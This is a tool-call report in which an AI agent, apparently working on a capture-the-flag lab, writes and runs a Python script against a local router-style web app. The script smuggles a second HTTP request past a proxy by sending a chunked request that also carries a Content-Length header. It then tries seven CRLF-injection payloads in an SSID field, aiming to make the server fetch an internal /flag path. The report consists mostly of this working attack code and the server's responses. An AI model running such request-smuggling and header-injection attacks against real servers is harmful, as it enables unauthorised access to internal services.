# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-15
- **Identifier**: ssrf_crlf_pipe_inject_test
- **Call ID**: 3JG0yGBCFeNzA0kaAhrfhvLUFS0

## Parameters

Parameter generation took **48.75s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "bash",
  "identifier": "ssrf_crlf_pipe_inject_test",
  "params": {
    "timeout": 90
  }
}
```

<|TOOL_PARAM_command_Rgffg|>
cat > /tmp/ssrf_crlf_pipe.py << 'PYEOF'
import socket, re, time

TARGET = ("127.0.0.1", 32852)

def recv_t(sock, dur):
    sock.settimeout(0.3)
    data = b""
    end = time.time() + dur
    while time.time() < end:
        try:
            c = sock.recv(8192)
            if not c:
                break
            data += c
        except socket.timeout:
            continue
        except:
            break
    return data

def login_ka():
    s = socket.create_connection(TARGET, timeout=5)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    body = b"username=test&password=test"
    req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: keep-alive\r\n\r\n" + body
    s.sendall(req)
    r = recv_t(s, 2)
    m = re.search(rb"Set-Cookie:\s*(session=[^;\r\n]+)", r)
    return s, (m.group(1).decode() if m else None)

def make_smuggle(cookie, body_content):
    smug = (f"POST /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body_content)}\r\nConnection: keep-alive\r\n\r\n{body_content}").encode()
    outer_body = b"0\r\n\r\n" + smug
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
    return outer

def test_payload(cookie, label, body_content):
    sock, fresh_cookie = login_ka()
    if not fresh_cookie:
        print(f"  {label}: LOGIN FAILED")
        return
    outer = make_smuggle(fresh_cookie, body_content)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    sock.close()
    
    d = data.decode("latin-1", errors="replace")
    sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
    cls = re.findall(r"Content-Length:\s*(\d+)", d)
    flags = re.findall(r"flag\{[^}]+\}", d, re.I)
    wifi = "WiFiChipset" in d or "Bootloader" in d
    
    # Check for different CL than baseline 734
    non_734 = [c for c in cls if c != "734"]
    print(f"  {label}:")
    print(f"    statuses={sts} CLs={cls} wifi={wifi} flags={flags}")
    if non_734 and not wifi:
        print(f"    [!!!] NEW PATH TRIGGERED! Non-WiFiChipset responses: {non_734}")
    elif non_734 and wifi:
        print(f"    [i] Mixed responses (WiFiChipset + others): {non_734}")
    if flags:
        print(f"    [!!!] FLAG FOUND: {flags}")
    
    # Show full response headers if interesting
    if len(sts) > 1:
        for i, block in enumerate(re.split(r"(?=HTTP/1\.[01] \d{3})", d)):
            if not block.startswith("HTTP"): continue
            hdr_end = block.find("\r\n\r\n")
            hdrs = block[:hdr_end] if hdr_end > 0 else block[:300]
            print(f"    [resp {i}] {hdrs[:300]}")
    
    return data

print("=" * 60)
print("SSRF CRLF PIPE INJECTION TEST")
print("Goal: Inject CRLF in SSID to alter Flask's internal HTTP request")
print("=" * 60)

# Payload 1: URL-encoded CRLF in SSID
print("\n[P1] URL-encoded CRLF in SSID:")
p1_body = "ssid=TEST%0d%0aGET%20/flag%20HTTP/1.1%0d%0aHost%3Ainternal.router%0d%0a%0d%0a&password=x&security=None"
test_payload(None, "P1", p1_body)

# Payload 2: Actual CRLF bytes in SSID (raw, not URL-encoded)
print("\n[P2] Actual CRLF in SSID (raw bytes in body):")
p2_body = b"ssid=TEST\r\nGET /flag HTTP/1.1\r\nHost: internal.router\r\n\r\n" + b"\r\n&password=x&security=None"
# Need binary-safe version
sock, cookie = login_ka()
if cookie:
    smug = b"POST /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: " + cookie.encode() + b"\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(p2_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + p2_body
    outer_body = b"0\r\n\r\n" + smug
    outer = b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    sock.close()
    d = data.decode("latin-1", errors="replace")
    sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
    cls = re.findall(r"Content-Length:\s*(\d+)", d)
    flags = re.findall(r"flag\{[^}]+\}", d, re.I)
    print(f"    statuses={sts} CLs={cls} flags={flags}")
    if "734" not in cls and sts:
        print(f"    [!!!] PATH CHANGED - no WiFiChipset response!")

# Payload 3: Double-encoded CRLF
print("\n[P3] Double URL-encoded CRLF:")
p3_body = "ssid=TEST%250d%250aGET%2520/flag%2520HTTP/1.1%250d%250aHost%253Ainternal.router%250d%250a%250d%250a&password=x&security=None"
test_payload(None, "P3", p3_body)

# Payload 4: LF only (some servers accept bare LF)
print("\n[P4] LF-only injection:")
p4_body = b"ssid=TEST\nGET /flag HTTP/1.1\nHost: internal.router\n\n&password=x&security=None"
sock, cookie = login_ka()
if cookie:
    smug = b"POST /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: " + cookie.encode() + b"\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(p4_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + p4_body
    outer_body = b"0\r\n\r\n" + smug
    outer = b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    sock.close()
    d = data.decode("latin-1", errors="replace")
    sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
    cls = re.findall(r"Content-Length:\s*(\d+)", d)
    flags = re.findall(r"flag\{[^}]+\}", d, re.I)
    print(f"    statuses={sts} CLs={cls} flags={flags}")
    if "734" not in cls and sts:
        print(f"    [!!!] PATH CHANGED!")

# Payload 5: Very long SSID to cause buffer overflow/truncation
print("\n[P5] Very long SSID (2048 chars):")
p5_body = "ssid=" + "A" * 2048 + "&password=x&security=None"
test_payload(None, "P5", p5_body)

# Payload 6: SSID with CRLF injecting into X-Forwarded-For or other header
print("\n[P6] CRLF in SSID targeting header injection path:")
p6_body = "ssid=TEST\r\nX-Injected: YES\r\nGET /flag HTTP/1.1\r\nHost: internal.router\r\n\r\n"
sock, cookie = login_ka()
if cookie:
    p6_bytes = p6_body.encode("latin-1")
    smug = b"POST /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: " + cookie.encode() + b"\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(p6_bytes)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + p6_bytes
    outer_body = b"0\r\n\r\n" + smug
    outer = b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    sock.close()
    d = data.decode("latin-1", errors="replace")
    sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
    cls = re.findall(r"Content-Length:\s*(\d+)", d)
    flags = re.findall(r"flag\{[^}]+\}", d, re.I)
    print(f"    statuses={sts} CLs={cls} flags={flags}")
    if "734" not in cls and sts:
        print(f"    [!!!] PATH CHANGED!")
    if "X-Injected" in d:
        print(f"    [!!!] HEADER INJECTION CONFIRMED!")

# Payload 7: CRLF targeting security/ssid to inject into internal GET query string
print("\n[P7] CRLF in SSID with query string continuation:")
p7_body = "ssid=TEST%0d%0a%0d%0aGET%20/flag%20HTTP/1.1%0d%0aHost%3A%20internal.router%0d%0a%0d%0a&security=None&password=x"
test_payload(None, "P7", p7_body)

print("\n" + "=" * 60)
print("[DONE] All payloads tested. If no [!!!] appeared, internal path is hardcoded and not influenced by SSID content.")
print("=" * 60)
PYEOF
python3 /tmp/ssrf_crlf_pipe.py
<|TOOL_PARAM_command_END_Rgffg|>
``````````

### Parsed Parameters (YAML)

``````````yaml
command: "cat > /tmp/ssrf_crlf_pipe.py << 'PYEOF'\nimport socket, re, time\n\nTARGET = (\"127.0.0.1\", 32852)\n\ndef recv_t(sock, dur):\n    sock.settimeout(0.3)\n    data = b\"\"\n    end = time.time() + dur\n    while time.time() < end:\n        try:\n            c = sock.recv(8192)\n            if not c:\n                break\n            data += c\n        except socket.timeout:\n            continue\n        except:\n            break\n    return data\n\ndef login_ka():\n    s = socket.create_connection(TARGET, timeout=5)\n    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)\n    body = b\"username=test&password=test\"\n    req = b\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: 27\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + body\n    s.sendall(req)\n    r = recv_t(s, 2)\n    m = re.search(rb\"Set-Cookie:\\s*(session=[^;\\r\\n]+)\", r)\n    return s, (m.group(1).decode() if m else None)\n\ndef make_smuggle(cookie, body_content):\n    smug = (f\"POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nCookie: {cookie}\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body_content)}\\r\\nConnection: keep-alive\\r\\n\\r\\n{body_content}\").encode()\n    outer_body = b\"0\\r\\n\\r\\n\" + smug\n    outer = (b\"POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nTransfer-Encoding: chunked\\r\\nContent-Length: \" + str(len(outer_body)).encode() + b\"\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + outer_body)\n    return outer\n\ndef test_payload(cookie, label, body_content):\n    sock, fresh_cookie = login_ka()\n    if not fresh_cookie:\n        print(f\"  {label}: LOGIN FAILED\")\n        return\n    outer = make_smuggle(fresh_cookie, body_content)\n    sock.sendall(outer)\n    time.sleep(0.5)\n    data = recv_t(sock, 4)\n    sock.close()\n    \n    d = data.decode(\"latin-1\", errors=\"replace\")\n    sts = re.findall(r\"HTTP/1\\.[01] (\\d{3})\", d)\n    cls = re.findall(r\"Content-Length:\\s*(\\d+)\", d)\n    flags = re.findall(r\"flag\\{[^}]+\\}\", d, re.I)\n    wifi = \"WiFiChipset\" in d or \"Bootloader\" in d\n    \n    # Check for different CL than baseline 734\n    non_734 = [c for c in cls if c != \"734\"]\n    print(f\"  {label}:\")\n    print(f\"    statuses={sts} CLs={cls} wifi={wifi} flags={flags}\")\n    if non_734 and not wifi:\n        print(f\"    [!!!] NEW PATH TRIGGERED! Non-WiFiChipset responses: {non_734}\")\n    elif non_734 and wifi:\n        print(f\"    [i] Mixed responses (WiFiChipset + others): {non_734}\")\n    if flags:\n        print(f\"    [!!!] FLAG FOUND: {flags}\")\n    \n    # Show full response headers if interesting\n    if len(sts) > 1:\n        for i, block in enumerate(re.split(r\"(?=HTTP/1\\.[01] \\d{3})\", d)):\n            if not block.startswith(\"HTTP\"): continue\n            hdr_end = block.find(\"\\r\\n\\r\\n\")\n            hdrs = block[:hdr_end] if hdr_end > 0 else block[:300]\n            print(f\"    [resp {i}] {hdrs[:300]}\")\n    \n    return data\n\nprint(\"=\" * 60)\nprint(\"SSRF CRLF PIPE INJECTION TEST\")\nprint(\"Goal: Inject CRLF in SSID to alter Flask's internal HTTP request\")\nprint(\"=\" * 60)\n\n# Payload 1: URL-encoded CRLF in SSID\nprint(\"\\n[P1] URL-encoded CRLF in SSID:\")\np1_body = \"ssid=TEST%0d%0aGET%20/flag%20HTTP/1.1%0d%0aHost%3Ainternal.router%0d%0a%0d%0a&password=x&security=None\"\ntest_payload(None, \"P1\", p1_body)\n\n# Payload 2: Actual CRLF bytes in SSID (raw, not URL-encoded)\nprint(\"\\n[P2] Actual CRLF in SSID (raw bytes in body):\")\np2_body = b\"ssid=TEST\\r\\nGET /flag HTTP/1.1\\r\\nHost: internal.router\\r\\n\\r\\n\" + b\"\\r\\n&password=x&security=None\"\n# Need binary-safe version\nsock, cookie = login_ka()\nif cookie:\n    smug = b\"POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nCookie: \" + cookie.encode() + b\"\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: \" + str(len(p2_body)).encode() + b\"\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + p2_body\n    outer_body = b\"0\\r\\n\\r\\n\" + smug\n    outer = b\"POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nTransfer-Encoding: chunked\\r\\nContent-Length: \" + str(len(outer_body)).encode() + b\"\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + outer_body\n    sock.sendall(outer)\n    time.sleep(0.5)\n    data = recv_t(sock, 4)\n    sock.close()\n    d = data.decode(\"latin-1\", errors=\"replace\")\n    sts = re.findall(r\"HTTP/1\\.[01] (\\d{3})\", d)\n    cls = re.findall(r\"Content-Length:\\s*(\\d+)\", d)\n    flags = re.findall(r\"flag\\{[^}]+\\}\", d, re.I)\n    print(f\"    statuses={sts} CLs={cls} flags={flags}\")\n    if \"734\" not in cls and sts:\n        print(f\"    [!!!] PATH CHANGED - no WiFiChipset response!\")\n\n# Payload 3: Double-encoded CRLF\nprint(\"\\n[P3] Double URL-encoded CRLF:\")\np3_body = \"ssid=TEST%250d%250aGET%2520/flag%2520HTTP/1.1%250d%250aHost%253Ainternal.router%250d%250a%250d%250a&password=x&security=None\"\ntest_payload(None, \"P3\", p3_body)\n\n# Payload 4: LF only (some servers accept bare LF)\nprint(\"\\n[P4] LF-only injection:\")\np4_body = b\"ssid=TEST\\nGET /flag HTTP/1.1\\nHost: internal.router\\n\\n&password=x&security=None\"\nsock, cookie = login_ka()\nif cookie:\n    smug = b\"POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nCookie: \" + cookie.encode() + b\"\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: \" + str(len(p4_body)).encode() + b\"\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + p4_body\n    outer_body = b\"0\\r\\n\\r\\n\" + smug\n    outer = b\"POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nTransfer-Encoding: chunked\\r\\nContent-Length: \" + str(len(outer_body)).encode() + b\"\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + outer_body\n    sock.sendall(outer)\n    time.sleep(0.5)\n    data = recv_t(sock, 4)\n    sock.close()\n    d = data.decode(\"latin-1\", errors=\"replace\")\n    sts = re.findall(r\"HTTP/1\\.[01] (\\d{3})\", d)\n    cls = re.findall(r\"Content-Length:\\s*(\\d+)\", d)\n    flags = re.findall(r\"flag\\{[^}]+\\}\", d, re.I)\n    print(f\"    statuses={sts} CLs={cls} flags={flags}\")\n    if \"734\" not in cls and sts:\n        print(f\"    [!!!] PATH CHANGED!\")\n\n# Payload 5: Very long SSID to cause buffer overflow/truncation\nprint(\"\\n[P5] Very long SSID (2048 chars):\")\np5_body = \"ssid=\" + \"A\" * 2048 + \"&password=x&security=None\"\ntest_payload(None, \"P5\", p5_body)\n\n# Payload 6: SSID with CRLF injecting into X-Forwarded-For or other header\nprint(\"\\n[P6] CRLF in SSID targeting header injection path:\")\np6_body = \"ssid=TEST\\r\\nX-Injected: YES\\r\\nGET /flag HTTP/1.1\\r\\nHost: internal.router\\r\\n\\r\\n\"\nsock, cookie = login_ka()\nif cookie:\n    p6_bytes = p6_body.encode(\"latin-1\")\n    smug = b\"POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nCookie: \" + cookie.encode() + b\"\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: \" + str(len(p6_bytes)).encode() + b\"\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + p6_bytes\n    outer_body = b\"0\\r\\n\\r\\n\" + smug\n    outer = b\"POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nTransfer-Encoding: chunked\\r\\nContent-Length: \" + str(len(outer_body)).encode() + b\"\\r\\nConnection: keep-alive\\r\\n\\r\\n\" + outer_body\n    sock.sendall(outer)\n    time.sleep(0.5)\n    data = recv_t(sock, 4)\n    sock.close()\n    d = data.decode(\"latin-1\", errors=\"replace\")\n    sts = re.findall(r\"HTTP/1\\.[01] (\\d{3})\", d)\n    cls = re.findall(r\"Content-Length:\\s*(\\d+)\", d)\n    flags = re.findall(r\"flag\\{[^}]+\\}\", d, re.I)\n    print(f\"    statuses={sts} CLs={cls} flags={flags}\")\n    if \"734\" not in cls and sts:\n        print(f\"    [!!!] PATH CHANGED!\")\n    if \"X-Injected\" in d:\n        print(f\"    [!!!] HEADER INJECTION CONFIRMED!\")\n\n# Payload 7: CRLF targeting security/ssid to inject into internal GET query string\nprint(\"\\n[P7] CRLF in SSID with query string continuation:\")\np7_body = \"ssid=TEST%0d%0a%0d%0aGET%20/flag%20HTTP/1.1%0d%0aHost%3A%20internal.router%0d%0a%0d%0a&security=None&password=x\"\ntest_payload(None, \"P7\", p7_body)\n\nprint(\"\\n\" + \"=\" * 60)\nprint(\"[DONE] All payloads tested. If no [!!!] appeared, internal path is hardcoded and not influenced by SSID content.\")\nprint(\"=\" * 60)\nPYEOF\npython3 /tmp/ssrf_crlf_pipe.py"
shell: ""
timeout: 90
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 90 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_3702865369.sh
[info] Stdout(stream):
============================================================
SSRF CRLF PIPE INJECTION TEST
Goal: Inject CRLF in SSID to alter Flask's internal HTTP request
============================================================

[P1] URL-encoded CRLF in SSID:
  P1:
    statuses=['405', '200', '500'] CLs=['153', '7764', '734'] wifi=True flags=[]
    [i] Mixed responses (WiFiChipset + others): ['153', '7764']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:06:50 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:06:50 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 7764
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=kFK-w8cX1ZeY1HtIVkZnc9qYdKaqXUfJOG1wA9zghGI; Expires=Wed, 14 Oct 2026 04:06:50
    [resp 3] HTTP/1.1 500 INTERNAL SERVER ERROR
&lt; Date: Fri, 04 Dec 2026 04:06:50 GMT
&lt; Server: Apache/2.4.67 (Debian)
&lt; Content-Length: 734
&lt; Content-Type: text/plain
&lt; X-Forwarded-Host: internal.router
&lt; X-Upstream-Proxy: mitmproxy (6.0.2)
&lt; Via: haproxy (2.0.5)
&lt; 
{ [734 bytes data]
* 

[P2] Actual CRLF in SSID (raw bytes in body):
    statuses=['405', '200', '500'] CLs=['153', '7764', '734'] flags=[]

[P3] Double URL-encoded CRLF:
  P3:
    statuses=['405', '200', '500'] CLs=['153', '7764', '734'] wifi=True flags=[]
    [i] Mixed responses (WiFiChipset + others): ['153', '7764']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:07:04 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:07:04 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 7764
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=Aw2Gjha6Fr3Ft_lVB6WRO5XjQV78AKPQF_PLDjkDLCY; Expires=Wed, 14 Oct 2026 04:07:04
    [resp 3] HTTP/1.1 500 INTERNAL SERVER ERROR
&lt; Date: Fri, 04 Dec 2026 04:07:04 GMT
&lt; Server: Apache/2.4.67 (Debian)
&lt; Content-Length: 734
&lt; Content-Type: text/plain
&lt; X-Forwarded-Host: internal.router
&lt; X-Upstream-Proxy: mitmproxy (6.0.2)
&lt; Via: haproxy (2.0.5)
&lt; 
{ [734 bytes data]
* 

[P4] LF-only injection:
    statuses=['405', '200', '500'] CLs=['153', '7764', '734'] flags=[]

[P5] Very long SSID (2048 chars):
  P5:
    statuses=['405', '200', '500'] CLs=['153', '7764', '734'] wifi=True flags=[]
    [i] Mixed responses (WiFiChipset + others): ['153', '7764']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:07:18 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:07:18 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 7764
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=oy3duV3CAuqwpyV9mAqqL4zTisCXiCSQVJrVE6dVzQc; Expires=Wed, 14 Oct 2026 04:07:18
    [resp 3] HTTP/1.1 500 INTERNAL SERVER ERROR
&lt; Date: Fri, 04 Dec 2026 04:07:18 GMT
&lt; Server: Apache/2.4.67 (Debian)
&lt; Content-Length: 734
&lt; Content-Type: text/plain
&lt; X-Forwarded-Host: internal.router
&lt; X-Upstream-Proxy: mitmproxy (6.0.2)
&lt; Via: haproxy (2.0.5)
&lt; 
{ [734 bytes data]
* 

[P6] CRLF in SSID targeting header injection path:
    statuses=['405', '200', '500'] CLs=['153', '7764', '734'] flags=[]

[P7] CRLF in SSID with query string continuation:
  P7:
    statuses=['405', '200', '500'] CLs=['153', '7764', '734'] wifi=True flags=[]
    [i] Mixed responses (WiFiChipset + others): ['153', '7764']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:07:32 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:07:32 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 7764
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=fPfgLrMWGU8Oq9YJj1RHAeAdZ-55OSU7MQ6l0Ym5k7k; Expires=Wed, 14 Oct 2026 04:07:32
    [resp 3] HTTP/1.1 500 INTERNAL SERVER ERROR
&lt; Date: Fri, 04 Dec 2026 04:07:32 GMT
&lt; Server: Apache/2.4.67 (Debian)
&lt; Content-Length: 734
&lt; Content-Type: text/plain
&lt; X-Forwarded-Host: internal.router
&lt; X-Upstream-Proxy: mitmproxy (6.0.2)
&lt; Via: haproxy (2.0.5)
&lt; 
{ [734 bytes data]
* 

============================================================
[DONE] All payloads tested. If no [!!!] appeared, internal path is hardcoded and not influenced by SSID content.
============================================================

[info] Execution completed in 48s
[info] [SLOW EXECUTION: 48s] Python script took a while to complete.
[info] [ADVICE] For large data processing, save results to files for reuse across tasks:
[info]   - Data files: df.to_csv('/tmp/<name>.csv', index=False)
[info]   - Analysis results: json.dump(results, open('/tmp/results.json','w'), default=str)
``````````

## STDERR

(empty)
